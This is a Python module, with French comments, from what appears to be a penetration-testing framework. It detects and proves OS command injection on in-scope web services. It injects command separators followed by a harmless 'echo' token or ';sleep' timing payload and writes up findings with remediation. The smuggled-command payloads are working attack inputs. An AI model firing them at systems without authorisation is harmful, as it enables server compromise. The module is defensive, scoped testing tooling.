"""command_injection.py — preuve d'exécution de commandes côté serveur (RCE).

Ce module complète :mod:`modules.web_injection` : au lieu d'injecter du SQL ou du
HTML, on injecte un **séparateur de commandes** suivi d'une commande inoffensive
qui produit un jeton unique. Si le jeton revient dans la réponse, le serveur a
exécuté notre commande : c'est une exécution de code arbitraire, prouvée.

Méthode, dans cet ordre :

1. **Contrôle valide d'abord.** Une injection de commandes n'a de sens que si le
   point d'entrée exécute normalement quelque chose. Le module essaie plusieurs
   valeurs de contrôle (``127.0.0.1``, ``localhost``, ``1``) et retient la
   première qui répond correctement et assez vite. C'est ce qui manquait au
   module d'injection web : sur DVWA, ``ping 1`` échoue lentement (résolution
   DNS), le contrôle expirait et le point était abandonné à tort.
2. **Contrôle négatif.** Une variante neutre (``127.0.0.1-rto``) ne doit jamais
   produire le jeton : sans cela, une page qui réaffiche n'importe quelle entrée
   serait prise pour une RCE.
3. **Charges de séparation.** ``;``, ``&&``, ``|`` et le saut de ligne, chacun
   suivi de ``echo <jeton>``. Un seul séparateur qui fonctionne suffit à prouver
   l'exécution ; en tester plusieurs documente lesquels sont filtrés.
4. **Rebond temporel (aveugle).** Si aucun jeton ne revient, on mesure le temps
   de réponse de ``;sleep N`` contre le contrôle : un décalage net et
   reproductible prouve l'exécution même sans sortie visible.

Ce que le module ne fait pas : aucune commande destructive, aucune écriture de
fichier, aucune exfiltration, aucun shell sortant. Le jeton est un ``echo``
aléatoire ; c'est suffisant pour prouver la RCE et cela laisse la cible intacte.
"""

from __future__ import annotations

import contextlib
import secrets
import time
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from core.context import Context, Finding
from core.cvss import CvssError, base_score, severity_from_score
from core.net import HttpResponse, NetworkError, scoped_request
from core.scope import Scope, ScopeViolation, guard
from core.stealth import StealthProfile, get_profile
from modules.base import Module
from modules.web_injection import (
    MAX_POINTS,
    InjectionPoint,
    Page,
    _PageParser,
)

#: Valeurs essayées pour obtenir un contrôle « qui fonctionne ».
CONTROL_CANDIDATES = ("127.0.0.1", "localhost", "1")

#: Durée maximale acceptée pour un contrôle (ms). Au-delà, la commande sous-jacente
#: pend ou échoue : le test serait peu fiable et la mission trop lente.
MAX_CONTROL_MS = 12_000

#: Séparateurs de commandes testés, du plus discret au plus explicite.
SEPARATORS = (";", "&&", "|", "\n")

#: Nombre de séparateurs effectivement essayés (bornage explicite).
MAX_SEPARATORS = 4

#: Durée du rebond temporel et marge exigée (ms).
SLEEP_SECONDS = 6
TIMING_MARGIN_MS = 4_000

#: Vecteur CVSS : exécution de commandes sur un service exposé.
VECTOR_RCE = "CVSS:3.1/AV:N/AC:L/PR:{pr}/UI:N/S:U/C:H/I:H/A:H"

#: Paramètres qui portent typiquement une valeur exécutée par le serveur.
COMMAND_PARAM_HINTS = (
    "ip", "host", "hostname", "addr", "address", "domain", "target", "server",
    "cmd", "command", "exec", "execute", "run", "ping", "query", "shell", "arg",
    "url", "dest", "destination", "path", "file", "name", "user", "login",
)


def _marker() -> str:
    """Jeton imprévisible : impossible à confondre avec le contenu de la page."""
    return "rto" + secrets.token_hex(6)


class CommandInjection(Module):
    """Détecte et **prouve** une injection de commandes, sans effet destructeur."""

    name = "command-injection"
    phase = "exploit"
    attack_refs = ["T1059.004", "T1190"]
    min_severity = "critical"

    def __init__(
        self,
        stealth: StealthProfile | None = None,
        enabled: bool = False,
        dry_run: bool = False,
        timeout: float = 25.0,
        max_requests: int = 40,
        *,
        allow_timing: bool = True,
    ) -> None:
        self.stealth = stealth or get_profile("quiet")
        self.enabled = enabled
        self.dry_run = dry_run
        self.timeout = timeout
        self.max_requests = max_requests
        self.allow_timing = allow_timing
        self._budget = max_requests
        self._refused: set[str] = set()

    # ------------------------------------------------------------------ #
    def should_run(self, ctx: Context) -> bool:
        if not self.enabled or self.dry_run:
            return False
        return any(self._is_web(service) for service in ctx.all_services())

    @staticmethod
    def _is_web(service) -> bool:
        return service.name in ("http", "https", "http-proxy") or service.port in (80, 443, 8080, 8443)

    # ------------------------------------------------------------------ #
    def run(self, ctx: Context, scope: Scope) -> None:
        for service in ctx.all_services():
            if not self._is_web(service):
                continue
            try:
                guard(scope, service.host, port=service.port)
            except ScopeViolation:
                ctx.log(self.name, f"{service.host}:{service.port} hors périmètre, ignoré.")
                continue
            self._budget = self.max_requests
            self._scan_service(ctx, scope, service)

    def _scan_service(self, ctx: Context, scope: Scope, service) -> None:
        scheme = "https" if (service.name == "https" or service.port in (443, 8443)) else "http"
        base = f"{scheme}://{service.host}:{service.port}/"
        session = ctx.session_for(service.host, service.port)
        headers = session.headers() if session is not None else {}

        pages = self._crawl(scope, base, headers)
        points = self._points(pages, base)
        if not points:
            ctx.log(self.name, f"{base} : aucun paramètre testable pour l'injection de commandes.")
            return

        ctx.log(self.name, f"{base} : {len(points)} paramètre(s) à tester.")
        for point in points:
            if self._budget <= 0:
                ctx.log(self.name, "Budget de requêtes atteint : arrêt propre.")
                return
            self._test_point(ctx, scope, service, point, headers, session)

    # ------------------------------------------------------------------ #
    # Découverte des points d'entrée
    # ------------------------------------------------------------------ #
    def _crawl(self, scope: Scope, base: str, headers: dict[str, str]) -> list[Page]:
        """Parcourt quelques pages de la même origine (BFS borné, 8 pages)."""
        seen = {base}
        queue = [base]
        pages: list[Page] = []
        while queue and len(pages) < 8 and self._budget > 0:
            url = queue.pop(0)
            response = self._send(scope, url, headers=headers)
            if response is None or response.status >= 400:
                continue
            parser = _PageParser()
            with contextlib.suppress(Exception):  # pragma: no cover - HTMLParser tolérant
                parser.feed(response.text)
            final = response.url or url
            pages.append(Page(
                url=final,
                body=response.text,
                forms=tuple(parser.forms),
                links=tuple(parser.links),
            ))
            for link in parser.links:
                candidate = urlunsplit(urlsplit(urljoin_safe(final, link))._replace(fragment=""))
                if candidate in seen or not self._same_origin(base, candidate):
                    continue
                if any(part in candidate.lower() for part in ("logout", "setup", "install", "reset")):
                    continue
                seen.add(candidate)
                queue.append(candidate)
        return pages

    @staticmethod
    def _same_origin(base: str, url: str) -> bool:
        left, right = urlsplit(base), urlsplit(url)
        return (left.scheme, left.netloc) == (right.scheme, right.netloc)

    def _points(self, pages: list[Page], base: str) -> list[InjectionPoint]:
        """Collecte les paramètres, en priorisant ceux qui sont *exécutés*."""
        points: list[InjectionPoint] = []
        seen: set[tuple[str, str, str]] = set()

        def add(point: InjectionPoint) -> None:
            key = (point.method, urlsplit(point.url).path, point.param)
            if key in seen:
                return
            seen.add(key)
            points.append(point)

        for page in pages:
            for link in page.links:
                url = urljoin_safe(page.url, link)
                if not self._same_origin(base, url):
                    continue
                parts = urlsplit(url)
                for name, _ in parse_qsl(parts.query, keep_blank_values=True):
                    clean = urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query, ""))
                    add(InjectionPoint(url=clean, method="GET", param=name))
            for form in page.forms:
                if form.has_password:
                    continue
                action = urljoin_safe(page.url, form.action or page.url)
                if not self._same_origin(base, action):
                    continue
                for name in form.candidates()[:3]:
                    add(InjectionPoint(
                        url=action,
                        method="POST" if form.method == "post" else "GET",
                        param=name,
                        fields=tuple(form.base_values().items()),
                    ))

        points.sort(key=self._param_score, reverse=True)
        return points[:MAX_POINTS]

    @staticmethod
    def _param_score(point: InjectionPoint) -> int:
        name = point.param.lower()
        score = 2 if point.method == "POST" else 1
        if any(hint in name for hint in COMMAND_PARAM_HINTS):
            score += 3
        return score

    # ------------------------------------------------------------------ #
    # Requêtes
    # ------------------------------------------------------------------ #
    def _send(
        self,
        scope: Scope,
        url: str,
        *,
        method: str = "GET",
        headers: dict[str, str] | None = None,
        data: bytes | None = None,
    ) -> HttpResponse | None:
        if self._budget <= 0:
            return None
        self._budget -= 1
        self.stealth.sleep()
        started = time.monotonic()
        try:
            response = scoped_request(
                scope, url, method=method, headers=headers, data=data,
                timeout=self.timeout, retries=0, max_bytes=262144,
            )
        except NetworkError:
            return None
        except ScopeViolation:
            parts = urlsplit(url)
            self._refused.add(f"{parts.scheme}://{parts.netloc}")
            return None
        # On mesure nous-mêmes : c'est la base du rebond temporel.
        if response.elapsed_ms <= 0:
            response.elapsed_ms = int((time.monotonic() - started) * 1000)
        return response

    def _send_value(
        self,
        scope: Scope,
        point: InjectionPoint,
        value: str,
        headers: dict[str, str],
    ) -> HttpResponse | None:
        if point.method == "POST":
            payload = dict(point.fields)
            payload[point.param] = value
            return self._send(
                scope, point.url, method="POST",
                headers={**headers, "Content-Type": "application/x-www-form-urlencoded"},
                data=urlencode(payload).encode(),
            )
        parts = urlsplit(point.url)
        query = dict(point.fields)
        query.update(parse_qsl(parts.query, keep_blank_values=True))
        query[point.param] = value
        url = urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(query), ""))
        return self._send(scope, url, headers=headers)

    def _curl(self, point: InjectionPoint, value: str) -> str:
        """Commande de reproduction copiable, charge incluse."""
        if point.method == "POST":
            payload = dict(point.fields)
            payload[point.param] = value
            return f"curl -sS -X POST --data '{urlencode(payload)}' '{point.url}'"
        parts = urlsplit(point.url)
        query = dict(point.fields)
        query.update(parse_qsl(parts.query, keep_blank_values=True))
        query[point.param] = value
        url = urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(query), ""))
        return f"curl -sS '{url}'"

    @staticmethod
    def _describe(point: InjectionPoint) -> str:
        return f"{point.method} {point.url} (paramètre « {point.param} »)"

    # ------------------------------------------------------------------ #
    # Tests
    # ------------------------------------------------------------------ #
    def _test_point(
        self,
        ctx: Context,
        scope: Scope,
        service,
        point: InjectionPoint,
        headers: dict[str, str],
        session,
    ) -> None:
        control, control_value = self._find_control(scope, point, headers)
        if control is None:
            ctx.log(
                self.name,
                f"{self._describe(point)} ignoré : aucune valeur de contrôle ne produit de "
                "réponse correcte (la cible n'exécute probablement rien sur ce paramètre).",
            )
            return
        if control.elapsed_ms > MAX_CONTROL_MS:
            ctx.log(
                self.name,
                f"{self._describe(point)} ignoré : contrôle trop lent ({control.elapsed_ms} ms).",
            )
            return

        # Contrôle négatif : une valeur inexistante ne doit pas produire le jeton.
        marker = _marker()
        negative = self._send_value(scope, point, f"{control_value}-rto", headers)
        if negative is None:
            return
        if marker in negative.text:  # pragma: no cover - jeton unique, cas théorique
            ctx.log(self.name, f"{self._describe(point)} : réponse non fiable, test abandonné.")
            return

        proof = self._prove_execution(scope, point, headers, control_value, marker)
        if proof is not None:
            self._report(ctx, service, point, control_value, marker, proof, session)
            return

        if self.allow_timing and self._prove_timing(scope, point, headers, control_value):
            self._report(
                ctx, service, point, control_value, marker,
                {"timing": True, "separator": "sleep", "payload": f"{control_value};sleep {SLEEP_SECONDS}"},
                session,
            )
            return

        ctx.log(self.name, f"{self._describe(point)} : aucune exécution de commande prouvée.")

    def _find_control(
        self,
        scope: Scope,
        point: InjectionPoint,
        headers: dict[str, str],
    ) -> tuple[HttpResponse | None, str]:
        """Cherche une valeur qui produit une réponse exploitable et rapide."""
        best: tuple[HttpResponse | None, str] = (None, CONTROL_CANDIDATES[0])
        for candidate in CONTROL_CANDIDATES:
            response = self._send_value(scope, point, candidate, headers)
            if response is None or response.status >= 400:
                continue
            if best[0] is None or response.elapsed_ms < best[0].elapsed_ms:
                best = (response, candidate)
        return best

    @staticmethod
    def _is_reflection(body: str, marker: str) -> bool:
        """La page réaffiche-t-elle simplement la charge envoyée ?

        Distinction capitale : un shell n'imprime que le **jeton**, alors qu'une
        page qui réaffiche l'entrée renvoie toute la chaîne, ``echo <jeton>``
        comprise. Sans ce test, n'importe quel formulaire qui réaffiche la saisie
        passait pour une RCE — faux positif démontré par les tests.
        """
        lowered = body.lower()
        return f"echo {marker}" in lowered or f"echo+{marker}" in lowered

    def _prove_execution(
        self,
        scope: Scope,
        point: InjectionPoint,
        headers: dict[str, str],
        control_value: str,
        marker: str,
    ) -> dict[str, object] | None:
        """Envoie les séparateurs et cherche le jeton **produit** par la cible."""
        successes: list[tuple[str, str, int]] = []
        reflected = False
        for separator in SEPARATORS[:MAX_SEPARATORS]:
            payload = f"{control_value}{separator}echo {marker}"
            response = self._send_value(scope, point, payload, headers)
            if response is None:
                continue
            if marker not in response.text:
                continue
            if self._is_reflection(response.text, marker):
                # La charge revient telle quelle : le jeton vient de la page, pas
                # d'une commande exécutée. On arrête immédiatement.
                reflected = True
                break
            successes.append((separator, payload, response.status))
            if len(successes) >= 2:
                break
        if reflected and not successes:
            return None
        if not successes:
            return None
        return {
            "timing": False,
            "separator": successes[0][0],
            "payload": successes[0][1],
            "status": successes[0][2],
            "successes": successes,
        }

    def _prove_timing(
        self,
        scope: Scope,
        point: InjectionPoint,
        headers: dict[str, str],
        control_value: str,
    ) -> bool:
        """Rebond temporel : ``sleep`` doit allonger la réponse de façon nette.

        On exige trois choses : la charge dort, le contrôle qui suit ne dort pas
        (la latence n'a pas dérivé), et la marge dépasse ``TIMING_MARGIN_MS``.
        """
        baseline = self._send_value(scope, point, control_value, headers)
        if baseline is None:
            return False
        slow = self._send_value(scope, point, f"{control_value};sleep {SLEEP_SECONDS}", headers)
        if slow is None:
            return False
        after = self._send_value(scope, point, control_value, headers)
        if after is None:
            return False
        if slow.elapsed_ms - max(baseline.elapsed_ms, after.elapsed_ms) < TIMING_MARGIN_MS:
            return False
        # Une réponse 5xx immédiate n'est pas un rebond : on veut une vraie attente.
        return slow.status < 500 and baseline.status < 400

    # ------------------------------------------------------------------ #
    def _report(
        self,
        ctx: Context,
        service,
        point: InjectionPoint,
        control_value: str,
        marker: str,
        proof: dict[str, object],
        session,
    ) -> None:
        pr = "L" if session is not None else "N"
        try:
            score = base_score(VECTOR_RCE.format(pr=pr))
        except CvssError:  # pragma: no cover - vecteur constant
            score = None

        if proof.get("timing"):
            title = f"Exécution de commandes confirmée (rebond temporel) — paramètre « {point.param} »"
            evidence = (
                f"contrôle « {control_value} » : réponse normale | "
                f"charge {proof['payload']!r} : attente de {SLEEP_SECONDS}s non expliquée par la "
                "cible | contrôle suivant : réponse normale (pas de dérive de latence)"
            )
            _ = marker  # le jeton n'est pas utilisé pour un rebond temporel
            detail = (
                "Le paramètre est concaténé dans une commande système. Une charge contenant "
                "« sleep » allonge la réponse de plusieurs secondes, alors que le contrôle qui "
                "suit redevient immédiat : seul le serveur peut produire ce décalage. "
                "L'exécution de commandes est donc prouvée même sans sortie visible."
            )
        else:
            successes = proof.get("successes") or []
            separators = ", ".join(repr(item[0]) for item in successes) or repr(proof.get("separator"))
            title = f"Exécution de commandes confirmée (RCE) — paramètre « {point.param} »"
            lines = [
                f"contrôle « {control_value} » : réponse normale, jeton absent",
                f"contrôle négatif « {control_value}-rto » : jeton absent (aucun rejeu de l'entrée)",
            ]
            for separator, payload, status in successes:
                lines.append(
                    f"charge {payload!r} (séparateur {separator!r}) -> HTTP {status} | "
                    f"jeton « {marker} » présent dans la réponse, sans la chaîne echo "
                    "(donc produit par la cible, pas réfléchi)"
                )
            evidence = " | ".join(lines)
            detail = (
                f"Le paramètre est inséré dans une commande exécutée par le serveur. Les "
                f"séparateurs {separators} permettent d'ajouter une commande : le serveur a "
                f"renvoyé le jeton « {marker} » produit par notre « echo », ce qui démontre "
                "l'exécution de commandes arbitraires avec les privilèges du service web. "
                "L'impact est celui d'une compromission du serveur : lecture et modification "
                "des données applicatives, pivot vers le réseau interne."
            )

        ctx.add_finding(Finding(
            host=service.host,
            title=title,
            severity=severity_from_score(score) if score is not None else "critical",
            cvss=score,
            confidence="confirmed",
            detail=f"Point d'entrée : {self._describe(point)}. {detail}",
            evidence=evidence,
            source_module=self.name,
            attack_refs=["T1059.004", "T1190"],
            dedup_key=f"rce:{urlsplit(point.url).path}:{point.param}",
            remediation=(
                "Ne jamais construire une commande système à partir d'une entrée utilisateur : "
                "utiliser une API native (résolution DNS, bibliothèque ping) ou une liste "
                "d'arguments séparés sans passer par un shell. Valider l'entrée par liste blanche "
                "(adresse IP, nom d'hôte), exécuter le service avec un compte dédié sans droit "
                "système, et isoler l'application dans un conteneur à privilèges réduits "
                "(OWASP Top 10 A03, ANSSI — Guide d'hygiène, mesure 11)."
            ),
            steps=[
                f"Contrôle : {self._curl(point, control_value)}",
                f"Charge : {self._curl(point, str(proof.get('payload')))}   # le jeton doit revenir",
                "Après correctif : le jeton ne doit plus apparaître et la commande ne doit plus s'exécuter",
            ],
        ))
        ctx.log(self.name, f"Preuve RCE enregistrée sur {self._describe(point)}.")


def urljoin_safe(base: str, link: str) -> str:
    """``urljoin`` isolé pour rester testable et remplacer les imports locaux."""
    from urllib.parse import urljoin

    return urljoin(base, link)


__all__ = [
    "CONTROL_CANDIDATES",
    "MAX_CONTROL_MS",
    "SEPARATORS",
    "VECTOR_RCE",
    "CommandInjection",
]
